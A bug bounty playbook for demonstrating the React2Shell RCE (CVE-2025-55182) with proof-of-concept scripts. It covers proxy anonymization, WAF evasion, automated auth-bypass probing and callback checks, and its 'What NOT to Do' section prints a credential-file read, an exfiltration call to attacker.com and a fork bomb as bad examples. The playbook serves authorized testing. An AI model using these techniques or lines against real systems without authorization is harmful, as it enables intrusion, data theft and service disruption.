# React2Shell PoC Testing Playbook v2.18

**Version:** v2.18 | **Updated:** December 6, 2025

This playbook provides safe, one-liner proof-of-concept commands for demonstrating CVE-2025-55182 (React Server Components RCE) to bug bounty programs.

---

## Quick Start (One-Liners)

**Prerequisites:** Set your proxy environment variable once, then all commands work automatically.

```bash
# Set proxy (required for IP anonymization)
export PROXY="http://username:password@p.webshare.io:80"

# Step 1: Validate vulnerability exists (SAFE - no exploitation)
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json

# Step 2: Prove code execution with math calculation + auto auth bypass
python3 math_poc.py -u https://target.com -o math_evidence.json

# Step 3 (Optional): With callback verification (MOST CONVINCING)
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
```

That's it! The scripts automatically:
- Use your `$PROXY` for IP rotation
- Rotate user-agents to avoid WAF detection
- Add bug bounty headers (`X-Bug-Bounty-Handle: apskis`)
- **NEW: Auto-run auth bypass tests on 401/403 responses**
- Collect timestamps and metadata for evidence
- Save detailed JSON evidence files

---

## Environment Setup (Required)

### 1. Proxy Configuration (REQUIRED)

The POC scripts use the same proxy configuration as the scanner. Set one of these:

```bash
# Option 1: PROXY environment variable (Recommended)
export PROXY="http://username:password@p.webshare.io:80"

# Option 2: HTTP_PROXY/HTTPS_PROXY (Alternative)
export HTTP_PROXY="http://username:password@p.webshare.io:80"
export HTTPS_PROXY="http://username:password@p.webshare.io:80"
```

**Getting a Proxy:**
1. Sign up at https://webshare.io (free tier available)
2. Go to Dashboard → Proxy → Rotating Proxy
3. Copy your credentials
4. Format: `http://USERNAME:PASSWORD@p.webshare.io:80`

### 2. Callback Server (Optional - For Maximum Proof)

For the most convincing evidence, set up a callback server:

```bash
# Visit: https://webhook.site
# Copy your unique URL (e.g., https://webhook.site/abc123def456)
# Keep the page open to see incoming requests
```

---

## CRITICAL: Rules of Engagement

Before running any POC:

**ONLY IF:**
- Target is in-scope for the bug bounty program
- Scanner has confirmed vulnerability indicators
- Program rules allow PoC development
- You're following responsible disclosure

**NEVER:**
- Execute arbitrary commands on production
- Exfiltrate real data
- Cause service disruption
- Test on out-of-scope targets

---

## POC Scripts Overview

### Level 1: Safe Validation (`safe_poc_validator.py`)

**Purpose:** Confirm vulnerability exists without any code execution.

```bash
# Basic usage (uses $PROXY automatically)
python3 safe_poc_validator.py -u https://target.com

# Save evidence
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json

# With explicit proxy
python3 safe_poc_validator.py -u https://target.com --proxy "$PROXY" -o validation_evidence.json

# With increased timeout (slow connections)
python3 safe_poc_validator.py -u https://target.com --timeout 30 -o validation_evidence.json
```

**What it does:**
- Checks for WAF protection (Cloudflare, AWS WAF, Google Cloud Armor, Akamai)
- Tests RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Looks for Flight protocol indicators (`$$`, `Symbol(`, `react.element`)
- Provides confidence level (high/medium/none)
- Rotates user-agents automatically
- Saves metadata (timestamps, IPs, headers) to JSON

**Output Example:**
```
[+] Using proxy: http://****:****@p.webshare.io:80 (from PROXY env)
[+] No WAF detected
[*] Testing: https://target.com/_next/rsc
    [CRITICAL] VULNERABLE - Status: 200
    Flight protocol markers detected:
      • Flight protocol delimiter
      • React element marker
```

---

### Level 2: Code Execution Proof (`math_poc.py`)

**Purpose:** Demonstrate actual code execution using a harmless mathematical calculation. **Automatically tests auth bypasses on 401/403.**

```bash
# Basic usage (uses $PROXY automatically)
# If 401/403 received, automatically runs ~50 auth bypass tests
python3 math_poc.py -u https://target.com

# Save evidence
python3 math_poc.py -u https://target.com -o math_evidence.json

# With callback verification (MOST CONVINCING)
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json

# Disable auth bypass testing (faster, less traffic)
python3 math_poc.py -u https://target.com --no-auth-bypass
```

**What it does:**
- Generates random numbers (e.g., 5 + 3)
- Sends payload that attempts to execute calculation on server
- Checks response for calculation result (proves code execution)
- Optionally sends result to callback URL (double verification)
- **On 401/403: Automatically tests ~50 auth bypass techniques**
- Saves full metadata for evidence

**Why this is safe:**
- Only performs arithmetic (no system commands)
- No data exfiltration
- No file system access
- Easily explainable to bug bounty programs

---

## v2.18: Automatic Auth Bypass Testing

When `math_poc.py` receives a **401 Unauthorized** or **403 Forbidden** response, it automatically tests ~50 bypass techniques to find potential auth bypass → RCE chains.

### What Gets Tested

| Category | Techniques |
|----------|------------|
| **Path Manipulation** | Trailing slash, null byte, double slash, encoding, case variation, semicolon |
| **Method Variation** | GET, PUT, PATCH, OPTIONS instead of POST |
| **Header Injection** | X-Forwarded-For, X-Original-URL, X-Rewrite-URL, Host override, X-Real-IP |
| **Content-Type** | application/json, text/plain, form-urlencoded, none |
| **Next.js Specific** | RSC header, Next-Action variations, Next-Router-State-Tree |
| **Alt Endpoints** | /api/__nextjs_action, /_rsc, /api/invoke, etc. |

### Behavior

| Initial Response | Auth Bypass Tests |
|------------------|-------------------|
| **200 OK** | ❌ Skips (already working) |
| **401 Unauthorized** | ✅ Auto-runs ~50 tests |
| **403 Forbidden** | ✅ Auto-runs ~50 tests |
| **404 Not Found** | ❌ Skips (endpoint doesn't exist) |

### Output Example

```
[AUTO] 401 detected - running auth bypass tests...
    (disable with --no-auth-bypass)

============================================================
[AUTH BYPASS TESTING]
============================================================
[*] Testing 50 bypass techniques...
[*] Looking for non-401/403 responses...

[✓] Path: Trailing slash: HTTP 200 - POTENTIAL BYPASS!
[?] Header: X-Forwarded-For=127.0.0.1: HTTP 302 - Interesting response

============================================================
BYPASS TEST RESULTS
============================================================

[SUCCESS] Found 1 potential bypass(es)!
[!] These returned HTTP 200 - may allow unauthenticated access

  • Path: Trailing slash
    URL: https://target.com/_next/rsc/
    Method: POST
    Response: ...

[CRITICAL] If callback received, this is AUTH BYPASS + RCE chain!
```

### Bug Chain Reporting

If auth bypass techniques succeed, you may have discovered a **critical bug chain**:

```
AUTH BYPASS (401→200) + RCE (CVE-2025-55182) = CRITICAL SEVERITY
```

Report this as a chained vulnerability for maximum impact.

---

## Recommended Workflow

### Step 1: Validate Endpoint Exists

```bash
python3 safe_poc_validator.py -u https://vulnerable-target.com -o validation_evidence.json
```

**Expected output for vulnerable target:**
```
[CRITICAL] VULNERABILITY CONFIRMED
    Confidence: HIGH
    Evidence: Flight protocol markers detected
```

### Step 2: Setup Callback Server (Optional but Recommended)

1. Open https://webhook.site in your browser
2. Copy your unique URL
3. Keep the page open to monitor incoming requests

### Step 3: Execute Math POC with Callback

```bash
python3 math_poc.py \
  -u https://vulnerable-target.com \
  --callback https://webhook.site/YOUR-UNIQUE-ID \
  -o math_evidence.json
```

**What to look for:**
1. **In response:** Calculation result (e.g., "8" from "5 + 3")
2. **In webhook.site:** Incoming request from the server
3. **On 401/403:** Check bypass test results for potential chains

If callback received with a bypass technique, you have **AUTH BYPASS + RCE chain**.

### Step 4: Collect Evidence

Your evidence files are ready:
- `validation_evidence.json` - Endpoint validation results
- `math_evidence.json` - Code execution proof with metadata + auth bypass results
- Screenshot of webhook.site showing callback (if used)

---

## Automatic Metadata Collection

All POC scripts automatically capture and include in evidence:

| Metadata | Header | Purpose |
|----------|--------|---------|
| Bug Bounty Handle | `X-Bug-Bounty-Handle: apskis` | Identify your requests in target logs |
| Timestamp | `X-Timestamp: 2025-12-06T...` | Correlate with target's logs |
| Public IP | `X-Public-IP: 123.45.67.89` | Identify your proxy IP |
| User-Agent | Rotating Chrome/Firefox/Safari/Edge | WAF evasion |

**Why this matters:**
- Target can verify your testing in their logs
- Proves you're a legitimate security researcher
- Creates audit trail for responsible disclosure

---

## v2.18 Features

| Feature | Description |
|---------|-------------|
| **PROXY env var** | Automatically uses `$PROXY` if set |
| **User-Agent Rotation** | 10 different modern browser variants |
| **Internal Domain Detection** | Warns about `.internal.`, `.corp.`, etc. |
| **SSL Error Guidance** | Helpful messages for common SSL issues |
| **Timeout Control** | `--timeout` flag for slow connections |
| **CA Cert Support** | `--ca-cert` for internal/corporate sites |
| **Credential Masking** | Safe logging with `****:****` |
| **Auth Bypass Testing** | Auto-runs ~50 techniques on 401/403 |
| **Researcher Handle** | `--researcher` flag for custom bug bounty handle |
| **Expanded WAF Detection** | Detects 10+ WAFs (Cloudflare, AWS, Imperva, F5, etc.) |
| **Exit Codes** | 0=vulnerable, 1=not vulnerable, 2=bypass found |

---

## Command Reference

### safe_poc_validator.py (v2.18)

```
usage: safe_poc_validator.py [-h] -u URL [--callback CALLBACK] [--proxy PROXY]
                              [-o OUTPUT] [--timeout TIMEOUT] [--ca-cert CA_CERT]
                              [--researcher RESEARCHER]

Options:
  -u, --url URL          Target URL (required)
  --callback CALLBACK    Callback URL (webhook.site, requestbin)
  --proxy PROXY          Proxy URL (or set PROXY env var)
  -o, --output OUTPUT    Save results JSON
  --timeout TIMEOUT      Request timeout seconds (default: 15)
  --ca-cert CA_CERT      CA certificate bundle for internal sites
  --researcher RESEARCHER Bug bounty handle for headers (default: apskis)
```

### math_poc.py (v2.18)

```
usage: math_poc.py [-h] -u URL [-e ENDPOINT] [--proxy PROXY] [--callback CALLBACK]
                   [-o OUTPUT] [--timeout TIMEOUT] [--ca-cert CA_CERT] [--no-auth-bypass]
                   [--researcher RESEARCHER]

Options:
  -u, --url URL          Target URL (required)
  -e, --endpoint         RSC endpoint (default: /_next/rsc)
  --proxy PROXY          Proxy URL (or set PROXY env var)
  --callback CALLBACK    Callback URL to verify execution
  -o, --output OUTPUT    Save results to JSON
  --timeout TIMEOUT      Request timeout seconds (default: 15)
  --ca-cert CA_CERT      CA certificate bundle for internal sites
  --no-auth-bypass       Disable automatic auth bypass testing on 401/403
  --researcher RESEARCHER Bug bounty handle for headers (default: apskis)
```

---

## Evidence Collection Checklist

Before submitting your bug bounty report:

```
□ validation_evidence.json - Endpoint validation results
□ math_evidence.json - Code execution proof + auth bypass results
□ Screenshot of webhook.site callback (if used)
□ Screenshot of vulnerable endpoint response
□ Screenshot of React version in JS bundle (from scanner results)
□ Screenshot of successful auth bypass (if found)
□ Video recording of POC execution (optional but impressive)
```

---

## Troubleshooting

### Connection Issues

```bash
# Increase timeout for slow targets
python3 safe_poc_validator.py -u https://target.com --timeout 30

# For internal/corporate sites with custom CA
python3 safe_poc_validator.py -u https://internal.corp.com --ca-cert /path/to/ca-bundle.crt
```

### SSL Errors

The scripts provide guidance for common SSL errors:
- **WRONG_VERSION_NUMBER**: Target may require VPN/internal access
- **CERTIFICATE_VERIFY_FAILED**: Try `--ca-cert` option
- **TLS_ALERT_INTERNAL_ERROR**: Target may require client certificate

### WAF Blocking

The scripts automatically:
- Rotate user-agents
- Add legitimate-looking headers
- Rate-limit requests (2-second delays)

If still blocked, try:
1. Using a different proxy IP
2. Waiting 5-10 minutes before retrying
3. Checking if target has IP-based rate limiting

### 401/403 Responses

If you get 401/403, the script automatically tests auth bypasses. If all bypasses fail:
- The endpoint has proper authentication
- Try alternative endpoints from scanner results
- Report as "potentially vulnerable, requires authentication"

---

## What NOT to Do

**Don't run untested exploit code:**
```python
# BAD - Don't use random GitHub "PoCs"
os.system('cat /etc/passwd')  # NEVER
```

**Don't exfiltrate data:**
```python
# BAD - Don't steal data
requests.post('https://attacker.com', data=secrets)  # NEVER
```

**Don't cause disruption:**
```python
# BAD - Don't crash services
while True: fork()  # NEVER
```

---

## What TO Do

**Use the provided scripts:**
```bash
# GOOD - Safe validation
python3 safe_poc_validator.py -u https://target.com -o evidence.json

# GOOD - Math-based proof with auto auth bypass
python3 math_poc.py -u https://target.com --callback https://webhook.site/ID -o proof.json
```

**Document everything:**
```bash
# GOOD - Save all evidence
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
python3 math_poc.py -u https://target.com -o math_evidence.json
```

---

## Bug Bounty Report Template

When submitting to bug bounty programs, include:

### Title
```
Remote Code Execution (RCE) via CVE-2025-55182 in React Server Components
```

**If auth bypass found:**
```
Auth Bypass + Remote Code Execution Chain via CVE-2025-55182
```

### Summary
```
The target application uses React Server Components vulnerable to CVE-2025-55182,
allowing unauthenticated remote code execution. CVSS: 10.0 (Critical).

Evidence attached:
- validation_evidence.json
- math_evidence.json (includes auth bypass test results)
- callback_screenshot.png (if applicable)
```

### Severity
- **CVSS:** 10.0 (Critical)
- **Priority:** P0 (Active exploitation by Chinese APT groups since Dec 3, 2025)

### Steps to Reproduce
```bash
# 1. Run validation
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json

# 2. Run math POC (auto-tests auth bypasses on 401/403)
python3 math_poc.py -u https://target.com --callback https://webhook.site/ID -o math_evidence.json
```

### Recommended Fix
```bash
# Upgrade React
npm install react@19.0.1 react-dom@19.0.1
# Or use 19.1.2, 19.2.1+

# Upgrade Next.js (if applicable)
npm install next@15.0.5
# Or use 15.1.9, 15.2.6, 15.3.6, 15.4.8, 15.5.7, 16.0.7
```

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [AWS Threat Intelligence Report](https://aws.amazon.com/blogs/security/china-nexus-cyber-threat-groups-rapidly-exploit-react2shell-vulnerability-cve-2025-55182/)
- [SecurityWeek: Active Exploitation](https://www.securityweek.com/chinese-hackers-exploiting-react2shell-vulnerability/)

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations, callback verification, and auth bypass testing are sufficient evidence for any bug bounty program. Never cause actual harm.
